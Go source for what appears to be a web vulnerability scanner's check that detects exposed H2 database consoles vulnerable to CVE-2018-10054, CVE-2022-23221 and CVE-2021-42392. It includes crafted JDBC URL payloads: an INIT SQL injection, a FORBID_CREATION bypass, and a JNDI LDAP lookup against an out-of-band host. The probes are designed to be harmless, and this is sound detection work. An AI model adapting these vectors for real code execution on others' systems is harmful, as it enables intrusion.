package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(H2Console{}) }

const (
	ruleH2Mem      = "app.h2.cve-2018-10054"
	ruleH2Creation = "app.h2.cve-2022-23221"
	ruleH2JNDI     = "app.h2.cve-2021-42392"
)

// h2ConsolePaths are where the H2 web console is usually found: Spring
// Boot's, and the standalone server's root.
var h2ConsolePaths = []string{"/h2-console/", "/h2/", "/"}

var (
	h2Session = regexp.MustCompile(`login\.jsp\?jsessionid=([0-9a-f]+)`)
	// h2Build is the version in H2's error codes: [90149-204].
	h2Build = regexp.MustCompile(`\[\d{5}-(\d+)\]`)
)

// H2Console checks an H2 web console open to other hosts, through its
// sign-in form, which opens any JDBC URL with any driver:
//
//   - CVE-2018-10054 (1.4.197 and earlier): an in-memory database is
//     created on request, and its INIT runs SQL (CREATE ALIAS: Java).
//   - CVE-2022-23221 (1.4.198 to 2.1.209): the console's
//     FORBID_CREATION=TRUE is undone by FORBID_CREATION=FALSE and a
//     trailing backslash, so the same INIT runs.
//   - CVE-2021-42392 (1.1.100 to 2.0.204): the driver may be
//     javax.naming.InitialContext, so the URL is a JNDI name (LDAP: Java
//     code loaded). With --oob only.
//
// The INIT is CALL CAST('yawast<n>'||(a*b) AS INT) in a new in-memory
// database: the conversion error shows the product, computed by the
// database (no code, nothing on disk). The JNDI probe names an LDAP URL on
// the --oob host, whose server answers with nothing to load. Validated on
// H2 1.4.197, 2.0.204, 2.0.206, and 2.1.210 in test/labs/h2-console.
type H2Console struct{}

func (H2Console) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.h2-console",
		Name: "H2 console JDBC URL code execution (CVE-2022-23221, CVE-2018-10054, CVE-2021-42392)",
		Description: "On an H2 web console, signs in to a new in-memory database whose INIT computes a product into an " +
			"error (with FORBID_CREATION undone, as CVE-2022-23221 allows); with --oob, names an LDAP URL through JNDI " +
			"(CVE-2021-42392). No code runs; nothing is written.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "h2", "java", "rce", "oob"},
		Rules:         []string{ruleH2Mem, ruleH2Creation, ruleH2JNDI},
	}
}

// h2Login signs in to the console at base with driver and jdbcURL.
func h2Login(ctx context.Context, env *engine.Env, base *url.URL, driver, jdbcURL string) *httpx.Exchange {
	page, err := env.HTTP.Get(ctx, base.String())
	if err != nil {
		return nil
	}
	m := h2Session.FindSubmatch(page.Body)
	if m == nil {
		return nil
	}
	form := url.Values{"language": {"en"}, "setting": {"Generic H2 (Embedded)"}, "name": {"Generic H2 (Embedded)"},
		"driver": {driver}, "url": {jdbcURL}, "user": {"sa"}, "password": {""}}
	login := base.ResolveReference(&url.URL{Path: "login.do", RawQuery: "jsessionid=" + string(m[1])})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, login.String(), strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

func (H2Console) Run(ctx context.Context, env *engine.Env) error {
	var base *url.URL
	for _, p := range h2ConsolePaths {
		u := env.Target.ResolveReference(&url.URL{Path: p})
		ex, err := env.HTTP.Get(ctx, u.String())
		if err == nil && bytes.Contains(ex.Body, []byte("H2 Console")) && h2Session.Match(ex.Body) {
			base = u
			break
		}
	}
	if base == nil {
		return nil
	}
	loc := finding.Location{URL: base.ResolveReference(&url.URL{Path: "login.do"}).String(), Method: http.MethodPost,
		Parameter: "url", ParameterIn: "body"}
	m := make([]byte, 4)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m)
	a, b := airflowFactor(), airflowFactor()
	want := marker + strconv.FormatInt(a*b, 10)
	init := fmt.Sprintf("INIT=CALL CAST('%s'||(%d*%d) AS INT)", marker, a, b)
	db := "jdbc:h2:mem:" + marker
	var build string
	for _, try := range []struct{ rule, url, how string }{
		{ruleH2Mem, db + ";" + init, "a new in-memory database's INIT ran"},
		{ruleH2Creation, db + ";FORBID_CREATION=FALSE;" + init + ";AUTHZPWD=\\", "FORBID_CREATION=FALSE and a trailing backslash undid the console's FORBID_CREATION=TRUE, and the INIT ran"},
	} {
		ex := h2Login(ctx, env, base, "org.h2.Driver", try.url)
		if ex == nil {
			return nil
		}
		if v := h2Build.FindSubmatch(ex.Body); v != nil {
			build = string(v[1])
		}
		if !bytes.Contains(ex.Body, []byte(want)) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = try.url
		ev.Highlight = want
		ev.Data = map[string]string{"shown": try.how + ": the database computed the product into a conversion error",
			"h2_build": build}
		env.Emit(finding.Finding{RuleID: try.rule, Confidence: finding.ConfidenceCertain, Location: loc, Evidence: ev})
		break
	}
	if env.Settings.OOB == nil {
		return nil
	}
	sent := &inject.OOBProbe{}
	var payload string
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleH2JNDI, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{
				"driver": "javax.naming.InitialContext: the JDBC URL is looked up as a JNDI name",
			})}, true
	})
	if ok {
		payload = "ldap://" + host + "/" + marker
		sent.Sent(h2Login(ctx, env, base, "javax.naming.InitialContext", payload))
	}
	return nil
}
